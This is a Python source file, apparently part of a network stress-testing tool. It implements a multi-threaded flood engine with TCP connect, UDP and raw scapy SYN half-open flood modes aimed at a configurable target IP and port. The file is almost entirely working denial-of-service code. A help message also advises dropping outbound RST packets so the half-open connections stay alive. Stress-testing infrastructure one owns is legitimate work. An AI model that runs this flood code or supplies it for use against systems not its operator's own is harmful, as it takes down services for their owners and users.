"""SYN/UDP Flood Engine — port of Syn_Flood/Flood_ATTACK_QT.py.

Attack modes
------------
TCP : repeated TCP full-connect flood (send 16-byte random payload per conn)
UDP : repeated UDP datagram flood (1024-byte random payload per send)
SYN : raw half-open SYN flood (scapy) — sends crafted SYN packets and never
      completes the handshake. Uses the host's REAL source IP (no spoofing,
      per project policy). Needs scapy + Npcap + Administrator rights.

All modes run N concurrent daemon threads for `duration` seconds.
Progress (0-100) is reported via the AttackEngine callback every 100 ms.
"""

import logging
import os
import random
import socket
import threading
import time

from stress.core.interface import AttackConfig, AttackEngine
from stress.core.worker import progress_loop

log = logging.getLogger(__name__)


_SCAPY_INSTALL_HINT = (
    "SYN (raw half-open) mode requires scapy + Npcap and Administrator rights.\n"
    "  1) pip install scapy\n"
    "  2) Install Npcap from https://npcap.com  (enable 'WinPcap API-compatible')\n"
    "  3) Run this application as Administrator\n"
    "\n"
    "This mode sends from your REAL source IP — no spoofing (project policy §9).\n"
    "To keep half-open connections alive, drop your host's outbound RST packets\n"
    "(see README 'SYN raw mode' — Linux iptables / Windows WinDivert)."
)


def _ensure_scapy() -> None:
    """Raise a clear RuntimeError if scapy (and its backend) is unavailable.

    Called once before launching SYN workers so the UI/CLI fails fast with a
    helpful message instead of every worker thread dying silently.
    """
    try:
        from scapy.all import IP, TCP, conf  # noqa: F401
    except Exception as exc:  # ImportError, or Npcap/runtime init failure
        raise RuntimeError(_SCAPY_INSTALL_HINT) from exc


class SynFloodEngine(AttackEngine):

    def start(self) -> None:
        cfg = self._config
        if cfg.protocol.upper() == "SYN":
            _ensure_scapy()  # fail fast before mutating engine state
        self._stop_event.clear()
        self._running = True
        deadline = time.monotonic() + cfg.duration

        # ----------------------------------------------------------------
        # Worker functions
        # ----------------------------------------------------------------
        def _udp_worker(stop: threading.Event) -> None:
            data = os.urandom(1024)
            addr = (cfg.target_ip, cfg.target_port)
            while not stop.is_set() and time.monotonic() < deadline:
                try:
                    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
                    s.settimeout(3)
                    s.sendto(data, addr)
                    s.close()
                except OSError as exc:
                    log.debug("udp_worker OSError: %s", exc)

        def _tcp_worker(stop: threading.Event) -> None:
            data = os.urandom(16)
            while not stop.is_set() and time.monotonic() < deadline:
                s = None
                try:
                    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                    s.settimeout(3)
                    s.connect((cfg.target_ip, cfg.target_port))
                    s.send(data)
                except OSError as exc:
                    log.debug("tcp_worker OSError: %s", exc)
                finally:
                    if s:
                        s.close()

        def _syn_worker(stop: threading.Event) -> None:
            # Raw half-open SYN: craft SYN packets and never ACK. Real source IP
            # (no spoofing). scapy availability is validated in start() already.
            from scapy.all import IP, TCP, conf

            try:
                sock = conf.L3socket()
            except Exception as exc:  # needs Admin + Npcap at runtime
                log.error("syn_worker: raw socket open failed (Admin/Npcap?): %s", exc)
                return
            base = IP(dst=cfg.target_ip)
            dport = cfg.target_port
            try:
                while not stop.is_set() and time.monotonic() < deadline:
                    try:
                        pkt = base / TCP(
                            sport=random.randint(1024, 65535),
                            dport=dport,
                            flags="S",
                            seq=random.randint(0, 0xFFFFFFFF),
                        )
                        sock.send(pkt)
                    except OSError as exc:
                        log.debug("syn_worker OSError: %s", exc)
            finally:
                try:
                    sock.close()
                except Exception:
                    pass

        proto = cfg.protocol.upper()
        if proto == "SYN":
            worker_fn = _syn_worker
        elif proto == "UDP":
            worker_fn = _udp_worker
        else:
            worker_fn = _tcp_worker

        for _ in range(cfg.thread_count):
            t = threading.Thread(target=worker_fn, args=(self._stop_event,), daemon=True)
            t.start()

        log.info(
            "SynFloodEngine started: %s:%d %s %dt %ds",
            cfg.target_ip, cfg.target_port, cfg.protocol,
            cfg.thread_count, cfg.duration,
        )

        # ----------------------------------------------------------------
        # Progress thread — fires callback then cleans up
        # ----------------------------------------------------------------
        def _progress_and_finish() -> None:
            progress_loop(self._stop_event, cfg.duration, self._report)
            self._stop_event.set()
            self._running = False
            log.info("SynFloodEngine finished.")

        threading.Thread(target=_progress_and_finish, daemon=True).start()
